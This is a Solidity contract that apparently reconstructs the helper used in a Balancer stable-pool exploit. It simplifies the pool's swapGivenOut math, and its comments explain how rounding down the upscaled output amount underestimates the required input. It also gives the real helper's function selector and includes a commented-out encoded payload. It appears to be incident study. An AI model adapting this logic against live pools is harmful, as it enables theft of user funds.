// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import { Test, console } from "forge-std/Test.sol";
import "@balancer-labs/v2-solidity-utils/contracts/math/FixedPoint.sol";
import "@balancer-labs/v2-solidity-utils/contracts/helpers/ScalingHelpers.sol";
import "@balancer-labs/pool-stable/contracts/StableMath.sol";


import "./BalancerAttack.sol";

contract BalancerAttackerTwo {
    using FixedPoint for uint256;

    //can't figure out the name but im pretty sure this is the input structure
    //figured it out so this is basically a recreation of the _swapwithPool (but basically_swapGivenOut) but simplified without all the checks and reads. Since we know the direction, type of swap (given out - kind = 1), and values such as amp and fee, this is the "effective" logic (and params) that gets called through the pool swap logic
    //This is even the exact signature of the 'helper' exploit contract function - 0x524c9e20
    function swapGivenOut(
        uint256[] memory balances,
        uint256[] memory scalingFactors,
        uint256 tokenIn,
        uint256 tokenOut,
        uint256 amountOut,
        uint256 amp,
        uint256 fee
    ) external returns (uint256[] memory) {
        // bytes memory payload = hex'00000000000000000000000000000000000000000000000000000000000000e000000000000000000000000000000000000000000000000000000000000001400000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000100000000000000000000000000000000000000000000000000000000000105a60000000000000000000000000000000000000000000000000000000000030d4000000000000000000000000000000000000000000000000000005af3107a4000000000000000000000000000000000000000000000000000000000000000000200000000000000000000000000000000000000000000000000000000000105b800000000000000000000000000000000000000000000000000000000000105b800000000000000000000000000000000000000000000000000000000000000020000000000000000000000000000000000000000000000000de0b6b3a76400000000000000000000000000000000000000000000000000000eaf3dcf759a56ac';
        //     (uint256[] memory balancesTwo, uint256[] memory scalingFactorsTwo, uint256 tokenInTwo, uint256 tokenOutTwo, uint256 amountOutTwo, uint256 ampTwo, uint256 feeTwo) =
        // abi.decode(payload, (uint256[], uint256[], uint256, uint256, uint256, uint256, uint256));
        // console.log('--- DECODEd --- ');
        // for (uint i =0; i< balancesTwo.length; i++) {
        //     console.log('Balance from decode:', i, ':', balancesTwo[i]);
        // }
        // for (uint i =0; i< scalingFactorsTwo.length; i++) {
        //     console.log('Scaling Factor from decode:', i, ':', scalingFactorsTwo[i]);
        // }
        // console.log('Token In from decode:', tokenInTwo);
        // console.log('Token Out from decode:', tokenOutTwo);
        // console.log('Amount Out from decode:', amountOutTwo);
        // console.log('Amp from decode:', ampTwo);
        // console.log('Fee from decode:', feeTwo);
        // console.log('AmountOut input:', amountOut);
        
        _upscaleArray(balances, scalingFactors);

        uint256 amount = _upscale(amountOut, scalingFactors[tokenOut]); // alright well this is the core of the exploit as this actually rounds down the amount Out which in turns underestimates the required amountIn. For example, first round Exact calc results in 70,875.824329450750840712 but this function returns 70,875 when I suppose it should return 70876.
        // console.log('Upscaled amountOut:', amount);

        uint256 invariant = StableMath._calculateInvariant(amp, balances); // and this as well I suppose. (I think) This is the reason for the specific trickAmount of like 17, as I think lower (small) numbers will have precision loss w/ newtons method - this might be a misunderstnading of the trickAmt tho we'll see
        // console.log('Invariant: ', invariant);

        uint256 amountIn = StableMath._calcInGivenOut( // This is the core math of the swap that eventually gets called after all the checks and reads and logic and whatever in the pool logic
            amp,
            balances,
            tokenIn,
            tokenOut,
            amount,
            invariant
        );
        
        
        amountIn = _downscaleUp(amountIn, scalingFactors[tokenIn]);

        amountIn = _addSwapFeeAmount(amountIn, fee);

        _downscaleUpArray(balances, scalingFactors); // return it to the original balances (this is not in the actual Balancer _swapGivenOut function, but is needed for the exploit logic)

        balances[tokenIn] += amountIn;
        balances[tokenOut] -= amountOut;
        
        // for (uint i = 0; i < balances.length; i++) {
        //     console.log('New Balance:', i, ':', balances[i]);
        // }        

        return balances;
    }

    //Same function as in Balancer but instead of reading the pool's memory we just pass the fee directly
    function _addSwapFeeAmount(uint256 amount, uint256 fee) internal view returns (uint256) {
        // This returns amount + fee amount, so we round up (favoring a higher fee amount).
        return amount.divUp(fee.complement());
    }

}


